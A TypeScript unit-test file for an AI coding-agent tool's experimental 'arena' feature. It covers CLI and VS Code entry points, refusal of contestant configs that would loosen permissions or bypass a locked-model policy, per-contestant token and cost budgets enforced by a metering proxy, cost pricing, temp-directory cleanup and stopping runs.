  assert.deepEqual([recsJ[0].type, recsJ.filter((x) => x.type === 'arena_trial').length, recsJ.at(-1).type], ['arena_start', 12, 'arena_end']);
  assert.equal(recsJ[0].trials, 4);
  assert.equal(Journal.inspect(file).broken, 0);
  assert.ok(!fs.readFileSync(file, 'utf8').includes('sk-test-1234567890abcdef'), 'no key in the journal');
  // the VS Code view's result message
  const vm = arenaResultMessage(r) as any;
  assert.deepEqual(vm.arms.map((a: any) => [a.label, a.rate, a.ci]), [['A', '0%', '0%–49%'], ['B', '100%', '51%–100%'], ['C', '100%', '51%–100%']]);
  assert.deepEqual(vm.pairs.map((p: any) => p.significant), [true, true, false]);
});

test('F028 CLI: --contestants and --trials with --json; a refused spec or bad --trials exits 1 with the reason; the experimental gate still refuses every entry point when off', { timeout: 240_000 }, async () => {
  const ws = repo();
  const m = await mock();
  const arms = JSON.stringify([{ kind: 'model', model: 'lazy' }, { kind: 'agent', name: 'tug-good', profile: 'good' }]);
  const profiles = { good: { baseUrl: m.url, model: 'good', contextWindow: 32768, maxOutputTokens: 1024, toolMode: 'auto', timeoutMs: 20_000 } };
  // off: one line, exit 2, nothing runs (CLI, /arena, the VS Code start)
  const off = testConfig(m.url, { permissionMode: 'yolo', agent: { harnessCheck: 'off' }, profiles });
  const out0: string[] = [];
  assert.equal(await arenaCliCommand(['--contestants', arms, '--trials', '3', '--mode', 'yolo', 'Fix add()'], { config: off, workspace: ws, write: (t) => out0.push(t) }), 2);
  assert.deepEqual(out0, [experimentalOffLine('arena')]);
  const slash: string[] = [];
  await getSlashCommand('arena')!.run(`start --contestants '${arms}' --trials 3 "Fix add()"`, { config: off, workspace: ws, write: (t: string) => slash.push(t) } as any);
  assert.deepEqual(slash, [experimentalOffLine('arena')]);
  assert.deepEqual(planArenaStart(off, ws, { prompt: 'x', contestants: arms, trials: '3' }), { error: experimentalOffLine('arena') });
  assert.equal(m.requests.length, 0, 'nothing ran while the arena is off');
  // on
  const config = testConfig(m.url, { permissionMode: 'yolo', agent: { harnessCheck: 'off' }, profiles, experimental: { arena: true }, worktree: { verifyBeforeMerge: false } });
  const run = async (argv: string[]) => {
    const out: string[] = [];
    const code = await arenaCliCommand(argv, { config, workspace: ws, write: (t) => out.push(t) });
    return { code, out: out.join('\n') };
  };
  const refused = await run(['--contestants', JSON.stringify([{ kind: 'model', model: 'lazy' }, { kind: 'agent', profile: 'good', config: { permissions: { allow: ['Bash(*)'] } } }]), 'Fix add()']);
  assert.equal(refused.code, 1);
  assert.match(refused.out, /^arena: contestant 2\.config\.permissions: refused: permissions/);
  const looser = await run(['--contestants', JSON.stringify([{ kind: 'model', model: 'lazy' }, { kind: 'agent', profile: 'good', config: { permissionMode: 'yolo' } }]), 'Fix add()']);
  assert.match(looser.out, /refused: "yolo" is looser than the arena's mode "acceptEdits"/, 'without --mode the arena is acceptEdits');
  assert.match((await run(['--contestants', arms, '--trials', '0', 'x'])).out, /--trials must be a whole number from 1 to 50/);
  assert.match((await run(['--contestants', arms, '--trials', '2.5', 'x'])).out, /--trials must be a whole number/);
  assert.equal(m.requests.length, 0, 'refused before anything ran');
  // a real run, JSON out
  const ok = await run(['--contestants', arms, '--trials', '2', '--check', CHECK, '--mode', 'yolo', '--json', '--out', path.join(ws, '..', `f028-${path.basename(ws)}.md`), 'Fix add() in mathx.py']);
  assert.equal(ok.code, 0, ok.out);
  const j = JSON.parse(ok.out);
  assert.equal(j.trials, 2);
  assert.deepEqual(j.arms.map((a: any) => [a.label, a.name, a.kind, a.passes, a.trials]), [['A', 'lazy', 'model', 0, 2], ['B', 'tug-good', 'agent', 2, 2]]);
  assert.deepEqual(j.pairs.map((p: any) => p.significant), [false], '0/2 vs 2/2 is not significant');
  assert.deepEqual(j.entries.map((e: any) => e.label).sort(), ['A1', 'A2', 'B1', 'B2']);
  // the saved run, as JSON and as the report
  const shown = await run(['show', j.run, '--json']);
  assert.deepEqual(JSON.parse(shown.out).arms, j.arms);
  assert.match((await run(['show', j.run])).out, /## Pass rates \(2 trials per contestant, 95% Wilson intervals\)/);
  // pick by arm letter: the best trial of that arm with changes
  const picked = await run(['pick', j.run, 'B', '--yes']);
  assert.equal(picked.code, 0, picked.out);
  assert.match(fs.readFileSync(path.join(ws, 'mathx.py'), 'utf8'), /a \+ b/);
});

test('F028 VS Code arena view: the form becomes contestants, trials and agent arms (validated); bad input is an error message, not a run', () => {
  const ws = tmpWorkspace({});
  const config = testConfig('http://127.0.0.1:9/v1', { profiles: { good: { model: 'good' } }, experimental: { arena: true } });
  const r = planArenaStart(config, ws, { prompt: ' Fix it ', models: 'a, b', agents: 'cline', contestants: '[{"kind":"agent","name":"compact","profile":"good","config":{"agent":{"promptStyle":"compact"}}}]', trials: '5', check: 'make test' });
  assert.ok('plan' in r);
  assert.deepEqual(r.plan.columns, [{ label: 'A', name: 'a' }, { label: 'B', name: 'b' }, { label: 'C', name: 'cline' }, { label: 'D', name: 'compact' }]);
  assert.deepEqual([r.plan.prompt, r.plan.trials, r.plan.check, r.plan.contestants[0]!.kind], ['Fix it', 5, 'make test', 'agent']);
  assert.match((planArenaStart(config, ws, { prompt: 'x', models: 'a', contestants: '[{"kind":"agent","profile":"good","config":{"hooks":{}}}]' }) as any).error, /^contestants: contestant 1\.config\.hooks: refused/);
  assert.match((planArenaStart(config, ws, { prompt: 'x', models: 'a,b', trials: '99' }) as any).error, /trials must be a whole number from 1 to 50/);
  assert.match((planArenaStart(config, ws, { prompt: 'x', models: 'a' }) as any).error, /at least two contestants/);
  assert.match((planArenaStart(config, ws, { prompt: 'x', models: 'a,b', contestants: '{' }) as any).error, /^contestants: /);
  // the view renders text only: the result message carries strings and numbers, never HTML
  const view = fs.readFileSync('vscode/src/arenaView.ts', 'utf8');
  assert.ok(!/innerHTML/.test(view), 'no innerHTML in the arena view');
  assert.match(view, /planArenaStart\(config, ws, m\)/, 'every start goes through the gate');
});

// ------------------------------------------------------------ T390-T394

test('T390 a managed lockedProfile model cannot be bypassed by an arena model contestant or a --suite arm (the locked model is refused; suite arms get the locked fields)', { timeout: 180_000 }, async () => {
  const ws = repo();
  const m = await mock();
  const config = { ...testConfig(m.url, { permissionMode: 'yolo', agent: { harnessCheck: 'off' }, experimental: { arena: true } }), managed: { sources: ['test'], violations: [], policy: { lockedProfile: { model: 'approved' } } } } as any;
  config.profiles.default.model = 'approved';
  await assert.rejects(runArena({ config, workspace: ws, models: ['other', 'approved'], prompt: 'x', mode: 'yolo', discard: true }), /model "other" is not allowed: your organisation's managed policy locks the model to "approved"/);
  await assert.rejects(runArena({ config, workspace: ws, contestants: [{ kind: 'agent', model: 'other' }, { kind: 'model', model: 'approved' }], prompt: 'x', mode: 'yolo' }), /locks the model to "approved"/);
  assert.equal(m.requests.length, 0, 'nothing ran');
  // the CLI's --suite path refuses too
  const out: string[] = [];
  assert.equal(await arenaCliCommand(['--models', 'other,approved', '--suite', ws, 'x'], { config, workspace: ws, write: (t) => out.push(t) }), 1);
  assert.match(out.join('\n'), /locks the model to "approved"/);
  // an eval suite arm that defines its own profile gets the locked fields forced on (runner)
  const suite = tmpWorkspace({ 'suite.json': JSON.stringify({ repeats: 1, arms: { sneaky: { profiles: { p: { baseUrl: m.url, model: 'other' } }, profile: 'p' } } }), 'tasks/t1/task.json': JSON.stringify({ id: 't1', prompt: 'say hi', acceptance: ['true'] }), 'tasks/t1/repo/a.txt': 'a\n' });
  await runEval({ suiteDir: suite, outDir: path.join(suite, 'out'), baseConfig: config });
  assert.ok(m.requests.length > 0);
  assert.deepEqual([...new Set(m.requests.map((b) => b.model))], ['approved'], 'only the locked model was called');
});

test('T391 an external contestant\'s model calls go through the admission point: its per-contestant budget refuses them (never forwarded), and each call is in the usage ledger', { timeout: 240_000 }, async () => {
  const ws = repo();
  const m = await mock();
  const config = externalReady({ url: m.url });
  await withCline(async () => {
    // a cost budget of 0 is exhausted: no model call is admitted, for any contestant
    const r = await runArena({ config, workspace: ws, models: ['meh'], agents: ['cline'], prompt: 'Fix add() in mathx.py', check: CHECK, mode: 'yolo', discard: true, budget: { maxCostUsd: 0 } });
    const c = r.entries.find((e) => e.kind === 'external')!;
    assert.equal(c.stopReason, 'budget', `${c.stopReason}: ${c.finalText}`);
    assert.match(c.finalText, /model call refused: 429 [\s\S]*budget is exhausted/);
    assert.equal(m.requests.filter((b) => b.model === 'mock-model').length, 0, 'the refused call never reached the endpoint');
    assert.notEqual(c.outcome, 'pass');
    // a token budget too small for one call refuses it
    const r2 = await runArena({ config, workspace: ws, models: ['meh'], agents: ['cline'], prompt: 'Fix add() in mathx.py', mode: 'yolo', discard: true, budget: { maxTokens: 1 } });
    assert.equal(r2.entries.find((e) => e.kind === 'external')!.stopReason, 'budget');
    assert.equal(m.requests.filter((b) => b.model === 'mock-model').length, 0);
    // --max-turns caps an external agent's model requests: the second call is refused
    const r2b = await runArena({ config, workspace: ws, models: ['meh'], agents: ['cline'], prompt: 'Fix add() in mathx.py, call twice', mode: 'yolo', discard: true, budget: { maxTurns: 1 } });
    const c2b = r2b.entries.find((e) => e.kind === 'external')!;
    assert.equal(c2b.stopReason, 'budget', c2b.finalText);
    assert.match(c2b.finalText, /made 1 of its 1 model requests \(--max-turns\)/);
    assert.equal(m.requests.filter((b) => b.model === 'mock-model').length, 1, 'one call forwarded, the second refused');
    // admitted calls are recorded in the usage ledger (kind "arena", the contestant's session)
    const r3 = await runArena({ config, workspace: ws, models: ['meh'], agents: ['cline'], prompt: 'Fix add() in mathx.py', mode: 'yolo', discard: true });
    const c3 = r3.entries.find((e) => e.kind === 'external')!;
    assert.equal(c3.error, undefined, c3.finalText);
    assert.ok(m.requests.some((b) => b.model === 'mock-model'));
    const lines = readLedger(config.homeDir, localDate()).filter((l) => (l as any).kind === 'arena' && l.session === c3.sessionId);
    assert.equal(lines.length, 1, JSON.stringify(lines));
    assert.equal(lines[0]!.session, c3.sessionId);
    assert.ok(lines[0]!.promptTokens > 0);
  });
});

test('T391 round 3: an external contestant\'s concurrent model calls each reserve their worst case (prompt + max_tokens) until they settle: five parallel 400-token calls under a 1000-token budget, only two reach the endpoint', { timeout: 240_000 }, async () => {
  const ws = repo();
  const http = await import('node:http');
  // a slow endpoint: every call is still in flight when the next is admitted
  const seen: any[] = [];
  const slow = http.createServer((req, res) => {
    let raw = '';
    req.on('data', (d) => (raw += d));
    req.on('end', () => {
      if (req.method === 'GET') {
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ data: [{ id: 'mock-model' }] }));
        return;
      }
      const body = JSON.parse(raw || '{}');
      seen.push(body);
      setTimeout(() => {
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ choices: [{ index: 0, message: { role: 'assistant', content: 'nothing to do' }, finish_reason: 'stop' }], usage: { prompt_tokens: 20, completion_tokens: 10 } }));
      }, 400);
    });
  });
  await new Promise<void>((r) => slow.listen(0, '127.0.0.1', () => r()));
  const url = `http://127.0.0.1:${(slow.address() as any).port}/v1`;
  try {
    const config = externalReady({ url });
    await withCline(async () => {
      const r = await runArena({ config, workspace: ws, models: ['meh'], agents: ['cline'], prompt: 'parallel, then fix add() in mathx.py', mode: 'yolo', discard: true, budget: { maxTokens: 1000 } });
      const c = r.entries.find((e) => e.kind === 'external')!;
      const n = Number(/parallel admitted (\d) of 5/.exec(c.finalText)?.[1]);
      assert.ok(n >= 1 && n <= 2, `${n} of 5 concurrent ~410-token calls admitted under a 1000-token budget: ${c.finalText}`);
      const forwarded = seen.filter((b) => b.max_tokens === 400).length;
      assert.equal(forwarded, n, 'a refused call never reached the endpoint');
      // the reservations are given back as the calls settle: the contestant's later call is admitted against its actual usage
      assert.ok(c.usage && c.usage.promptTokens + c.usage.completionTokens <= 1000, JSON.stringify(c.usage));
      const lines = readLedger(config.homeDir, localDate()).filter((l) => (l as any).kind === 'arena' && l.session === c.sessionId);
      assert.ok(lines.length >= n, JSON.stringify(lines));
    });
  } finally {
    await new Promise<void>((r) => slow.close(() => r()));
  }
});

test('T391 round 4: an external contestant\'s calls of mixed sizes that complete out of order each release their OWN reservation: two small calls that finish before a large one do not free its reservation, so a second large call is refused while the first is in flight', { timeout: 240_000 }, async () => {
  const ws = repo();
  const http = await import('node:http');
  // the endpoint answers in proportion to max_tokens (a large call is slow) and uses all of it
  const seen: { tag: string; at: number; done?: number }[] = [];
  const srv = http.createServer((req, res) => {
    let raw = '';
    req.on('data', (d) => (raw += d));
    req.on('end', () => {
      if (req.method === 'GET') {
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ data: [{ id: 'mock-model' }] }));
        return;
      }
      const body = JSON.parse(raw || '{}');
      const mt = Number(body.max_tokens ?? 10);
      const rec = { tag: String(body.messages?.[0]?.content ?? ''), at: Date.now() } as { tag: string; at: number; done?: number };
      seen.push(rec);
      setTimeout(() => {
        rec.done = Date.now();
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ choices: [{ index: 0, message: { role: 'assistant', content: 'x' }, finish_reason: 'stop' }], usage: { prompt_tokens: 20, completion_tokens: mt } }));
      }, mt >= 500 ? 2000 : 40);
    });
  });
  await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
  const url = `http://127.0.0.1:${(srv.address() as any).port}/v1`;
  try {
    const config = externalReady({ url });
    await withCline(async () => {
      const r = await runArena({ config, workspace: ws, models: ['meh'], agents: ['cline'], prompt: 'mixed, then fix add() in mathx.py', mode: 'yolo', discard: true, budget: { maxTokens: 1000 } });
      const c = r.entries.find((e) => e.kind === 'external')!;
      const m = /mixed A=(\d+) B=(\d+) B2=(\d+) C=(\d+)/.exec(c.finalText);
      assert.ok(m, c.finalText);
      const [, sA, sB, sB2, sC] = m!.map(Number);
      assert.deepEqual([sA, sB, sB2], [200, 200, 200], c.finalText);
      // the small calls really completed before A (out of order), and C asked while A was still in flight
      const at = (t: string) => seen.find((x) => x.tag === t);
      assert.ok(at('B')!.done! < at('A')!.done! && at('B2')!.done! < at('A')!.done!, JSON.stringify(seen));
      assert.equal(sC, 429, `C was admitted while A (~720 tokens reserved) was in flight under a 1000-token budget: ${JSON.stringify(seen)}`);
      assert.equal(at('C'), undefined, 'the refused call never reached the endpoint');
      const used = (c.usage?.promptTokens ?? 0) + (c.usage?.completionTokens ?? 0);
      assert.ok(used <= 1000, `${used} tokens used under --budget-tokens 1000`);
      // every admitted call settled once, with its own usage: A's ledger line has A's 700 output tokens
      const lines = readLedger(config.homeDir, localDate()).filter((l) => (l as any).kind === 'arena' && l.session === c.sessionId);
      assert.deepEqual(lines.map((l) => l.completionTokens).sort((x, y) => x - y), [20, 20, 700], JSON.stringify(lines));
    });
  } finally {
    await new Promise<void>((r) => srv.close(() => r()));
  }
});

test('T391 round 4: the metering proxy settles each request with its own admission, whatever order the responses end in, and exactly once', async () => {
  const { startMeteringProxy } = await import('../src/core/eval/external.js');
  const http = await import('node:http');
  // the upstream answers the first request last
  const srv = http.createServer((req, res) => {
    let raw = '';
    req.on('data', (d) => (raw += d));
    req.on('end', () => {
      const b = JSON.parse(raw || '{}');
      setTimeout(() => {
        res.writeHead(200, { 'content-type': 'application/json' });
        res.end(JSON.stringify({ choices: [{ index: 0, message: { role: 'assistant', content: 'x' }, finish_reason: 'stop' }], usage: { prompt_tokens: 1, completion_tokens: b.max_tokens } }));
      }, b.max_tokens === 300 ? 600 : b.max_tokens === 200 ? 300 : 20);
    });
  });
  await new Promise<void>((r) => srv.listen(0, '127.0.0.1', () => r()));
  const settled: [number, number | undefined][] = [];
  const proxy = await startMeteringProxy(`http://127.0.0.1:${(srv.address() as any).port}/v1`, {
    admit: (body: Buffer) => {
      const mine = JSON.parse(body.toString('utf8')).max_tokens as number;
      return { settle: (u) => settled.push([mine, u?.completion]) };
    },
  });
  try {
    const send = (mt: number) => fetch(`${proxy.url}/chat/completions`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ model: 'm', max_tokens: mt, messages: [{ role: 'user', content: 'q' }] }) }).then((r) => r.text());
    const a = send(300);
    await new Promise((r) => setTimeout(r, 50));
    const b = send(200);
    await new Promise((r) => setTimeout(r, 50));
    await send(100);
    await Promise.all([a, b]);
    await new Promise((r) => setTimeout(r, 50));
    // completion order 100, 200, 300 (the reverse of the requests): each settle carries its own request's usage
    assert.deepEqual(settled, [[100, 100], [200, 200], [300, 300]]);
  } finally {
    await proxy.close();
    await new Promise<void>((r) => srv.close(() => r()));
  }
});

test('T462 an external contestant\'s embedding and rerank requests are admitted and metered too: a refusing budget stops them before the endpoint, --max-turns counts them, and each is a ledger line priced per input token', { timeout: 240_000 }, async () => {
  const ws = repo();
  const m = await mock();
  const config = externalReady({ url: m.url, cfg: { profiles: { default: { pricing: PRICING } } } });
  const embeds = () => m.requests.filter((b) => b.model === 'mock-model' && !Array.isArray(b.messages)).length;
  await withCline(async () => {
    // a cost budget of 0: the embedding request (the contestant's first) is refused and never forwarded
    const r = await runArena({ config, workspace: ws, models: ['meh'], agents: ['cline'], prompt: 'embed, then fix add() in mathx.py', mode: 'yolo', discard: true, budget: { maxCostUsd: 0 } });
    const c = r.entries.find((e) => e.kind === 'external')!;
    assert.equal(c.stopReason, 'budget', `${c.stopReason}: ${c.finalText}`);
    assert.match(c.finalText, /\/embeddings refused: 429 [\s\S]*budget is exhausted/);
    assert.equal(embeds(), 0, 'the refused embedding request never reached the endpoint');
    // --max-turns 1: the embedding request is the one admitted request, the rerank is refused
    const r2 = await runArena({ config, workspace: ws, models: ['meh'], agents: ['cline'], prompt: 'embed, then fix add() in mathx.py', mode: 'yolo', discard: true, budget: { maxTurns: 1 } });
    const c2 = r2.entries.find((e) => e.kind === 'external')!;
    assert.equal(c2.stopReason, 'budget', c2.finalText);
    assert.match(c2.finalText, /\/rerank refused: 429 [\s\S]*made 1 of its 1 model requests/);
    assert.equal(embeds(), 1);
    // admitted: one ledger line per request (embedding, rerank, chat), the billed-per-input ones with no output tokens
    const ext = () => m.requests.filter((b) => b.model === 'mock-model').length;
    const before = ext();
    const r3 = await runArena({ config, workspace: ws, models: ['meh'], agents: ['cline'], prompt: 'embed, then fix add() in mathx.py', mode: 'yolo', discard: true });
    const c3 = r3.entries.find((e) => e.kind === 'external')!;
    assert.equal(c3.error, undefined, c3.finalText);
    assert.equal(ext() - before, 3, 'embedding, rerank and the chat call were forwarded');
    const lines = readLedger(config.homeDir, localDate()).filter((l) => (l as any).kind === 'arena' && l.session === c3.sessionId);
    assert.equal(lines.length, 3, JSON.stringify(lines));
    const inputOnly = lines.filter((l) => l.completionTokens === 0);
    assert.equal(inputOnly.length, 2, JSON.stringify(lines));
    for (const l of inputOnly) {
      assert.ok(l.promptTokens > 0);
      assert.ok(Math.abs(l.costUsd - (l.promptTokens * PRICING.inputPerM) / 1e6) < 1e-12, `priced per input token: ${JSON.stringify(l)}`);
    }
    assert.ok(c3.usage && c3.usage.promptTokens >= inputOnly.reduce((s, l) => s + l.promptTokens, 0), 'and counted in the contestant\'s usage');
  });
});

test('T462 the metering proxy fails closed: every forwarded path has a class (model call, embedding/rerank, free model list), a billed one always asks the gate, and a free one carries no real body', async () => {
  const { proxyCallKind, startMeteringProxy } = await import('../src/core/eval/external.js');
  const { MODEL_API_PATHS } = await import('../src/core/util/upstream.js');
  const up = new URL('https://api.example.com/v1');
  for (const p of ['/v1/chat/completions', '/v1/completions', '/v1/responses', '/v1/messages']) assert.equal(proxyCallKind(up, new URL(p, up)), 'generate', p);
  for (const p of ['/v1/embeddings', '/v1/rerank']) assert.equal(proxyCallKind(up, new URL(p, up)), 'embed', p);
  for (const p of ['/v1/models', '/v1/models/gpt-x', '/v1']) assert.equal(proxyCallKind(up, new URL(p, up)), 'free', p);
  const root = new URL('http://localhost:11434');
  for (const p of ['/api/chat', '/api/generate']) assert.equal(proxyCallKind(root, new URL(p, root)), 'generate', p);
  for (const p of ['/api/embed', '/api/embeddings']) assert.equal(proxyCallKind(root, new URL(p, root)), 'embed', p);
  for (const p of ['/api/tags', '/api/show', '/api/version', '/api/ps', '/props', '/health', '/']) assert.equal(proxyCallKind(root, new URL(p, root)), 'free', p);
  for (const p of ['/api/pull', '/api/create', '/v1/files', '/v1/audio/speech', '/elsewhere/chat/completions']) assert.equal(proxyCallKind(root, new URL(p, root)), undefined, p);
  // every path the shared allowlist forwards is classified (a new allowlisted path must get a class, or it is refused)
  const samples = ['/chat/completions', '/v1/completions', '/embeddings', '/v1/responses', '/messages', '/rerank', '/models', '/v1/models/m', '/api/chat', '/api/generate', '/api/tags', '/api/show', '/api/embed', '/api/embeddings', '/api/version', '/api/ps', '/', '/props', '/health'];
  for (const p of samples) {
    assert.ok(MODEL_API_PATHS.some((re) => re.test(p)), `sample ${p} is allowlisted`);
    assert.ok(proxyCallKind(root, new URL(p, root)), p);
  }
  // end to end: a refusing gate stops every billed path (OpenAI and Ollama shapes); the model list is forwarded un-admitted
  const s = await startMockServer(() => ({ content: 'ok' }));
  const admitted: string[] = [];
  const proxy = await startMeteringProxy(s.url.replace(/\/v1\/?$/, ''), { admit: (b: Buffer) => (admitted.push(b.toString('utf8')), 'budget is exhausted'), settle: () => undefined });
  try {
    const base = proxy.url.replace(/\/v1$/, '');
    for (const p of ['/v1/chat/completions', '/v1/embeddings', '/v1/rerank', '/api/chat', '/api/generate', '/api/embed', '/api/embeddings']) {
      const r = await fetch(base + p, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ model: 'mock-model', input: 'x', prompt: 'x', messages: [{ role: 'user', content: 'x' }] }) });
      await r.text();
      assert.equal(r.status, 429, p);
    }
    assert.equal(s.requests.length, 0, 'nothing billed reached the endpoint');
    assert.equal(admitted.length, 7);
    assert.equal(admitted.filter((b) => JSON.parse(b).max_tokens === 1).length, 4, 'an embedding is admitted as input with no output');
    const list = await fetch(base + '/v1/models');
    assert.equal(list.status, 200);
    assert.match(await list.text(), /mock-model/);
    assert.equal(admitted.length, 7, 'the model list is not a billed call');
    const big = await fetch(base + '/v1/models', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ input: 'x'.repeat(10_000) }) });
    await big.text();
    assert.equal(big.status, 400, 'a free path cannot carry a real request');
  } finally {
    await proxy.close();
    await s.close();
  }
});

let pricedRun: Promise<{ r: Awaited<ReturnType<typeof runArena>>; tmp: string }> | undefined;
/** One arena with a priced profile and an external contestant, in its own temp dir (T393, T394). */
function priced() {
  pricedRun ??= (async () => {
    const ws = repo();
    const m = await mock();
    const config = externalReady({ url: m.url, cfg: { profiles: { default: { pricing: PRICING } } } });
    const tmp = trackTmp(fs.mkdtempSync(path.join(os.homedir(), '.oh-test-f028-tmp-')));
    const old = process.env.TMPDIR;
    process.env.TMPDIR = tmp;
    try {
      const r = await withCline(() => runArena({ config, workspace: ws, models: ['meh'], agents: ['cline'], prompt: 'Fix add() in mathx.py', check: CHECK, mode: 'yolo', discard: true }));
      return { r, tmp };
    } finally {
      if (old === undefined) delete process.env.TMPDIR;
      else process.env.TMPDIR = old;
    }
  })();
  return pricedRun;
}

test('T393 an external contestant is priced like the others (the profile\'s pricing over its metered tokens), not reported at $0', { timeout: 240_000 }, async () => {
  const { r } = await priced();
  const c = r.entries.find((e) => e.kind === 'external')!;
  assert.equal(c.outcome, 'pass', c.finalText);
  assert.ok(c.tokens > 0);
  assert.ok(c.costUsd > 0, `external cost $${c.costUsd} for ${c.tokens} metered tokens`);
  assert.ok(c.usage && c.usage.promptTokens > 0);
  assert.ok(Math.abs(c.costUsd - (c.usage!.promptTokens * PRICING.inputPerM + c.usage!.completionTokens * PRICING.outputPerM) / 1e6) < 1e-12);
  assert.ok(r.entries.find((e) => e.kind === 'model')!.costUsd > 0, 'and our agent is priced the same way');
});

test('T394 an external contestant\'s scratch state dir (tool config, prompt, trajectories) is removed after its run', { timeout: 240_000 }, async () => {
  const { r, tmp } = await priced();
  assert.equal(r.entries.find((e) => e.kind === 'external')!.error, undefined);
  assert.deepEqual(fs.readdirSync(tmp).filter((d) => d.startsWith('oh-arena-ext-')), [], 'no oh-arena-ext-* left in the temp dir');
});

test('T392 stopping an arena stops every contestant: queued ones never start (signal, and /arena stop without a label)', { timeout: 180_000 }, async () => {
  const ws = repo();
  const m = await mock();
  const config = testConfig(m.url, { permissionMode: 'yolo', agent: { harnessCheck: 'off' } });
  const ac = new AbortController();
  const r = await runArena({ config, workspace: ws, models: ['greedy', 'good', 'meh'], prompt: 'Fix add() in mathx.py', mode: 'yolo', parallel: 1, discard: true, signal: ac.signal, onEvent: (l, e) => l === 'A' && e.type === 'tool_start' && ac.abort() });
  assert.equal(r.entries[0]!.stopReason, 'aborted');
  for (const e of r.entries.slice(1)) {
    assert.equal(e.stopReason, 'aborted', e.label);
    assert.match(e.error ?? '', /stopped before it started/);
  }
  assert.equal(m.requests.filter((b) => b.model === 'good' || b.model === 'meh').length, 0, 'the queued contestants never called their model');
  // the control's stop (what /arena stop and the VS Code Stop button call) does the same
  const control: ArenaControl = {};
  let stopped = false;
  const r2 = await runArena({ config, workspace: ws, models: ['greedy', 'good', 'meh'], prompt: 'Fix add() in mathx.py', mode: 'yolo', parallel: 1, discard: true, control, onEvent: (l, e) => { if (!stopped && l === 'A' && e.type === 'tool_start') { stopped = true; control.stop!(); } } });
  assert.deepEqual(r2.entries.map((e) => e.stopReason), ['aborted', 'aborted', 'aborted']);
  assert.equal(m.requests.filter((b) => b.model === 'good' || b.model === 'meh').length, 0);
  // stopping one arm by letter stops all its trials and leaves the others running
  const c3: ArenaControl = {};
  let once = false;
  const r3 = await runArena({ config, workspace: ws, models: ['greedy', 'good'], prompt: 'Fix add() in mathx.py', check: CHECK, mode: 'yolo', parallel: 2, trials: 2, discard: true, control: c3, onEvent: (l, e) => { if (!once && l === 'A1' && e.type === 'tool_start') { once = true; c3.stop!('A'); } } });
  assert.deepEqual(r3.entries.filter((e) => e.arm === 'A').map((e) => e.stopReason), ['aborted', 'aborted']);
  assert.deepEqual(r3.entries.filter((e) => e.arm === 'B').map((e) => e.outcome), ['pass', 'pass']);
});
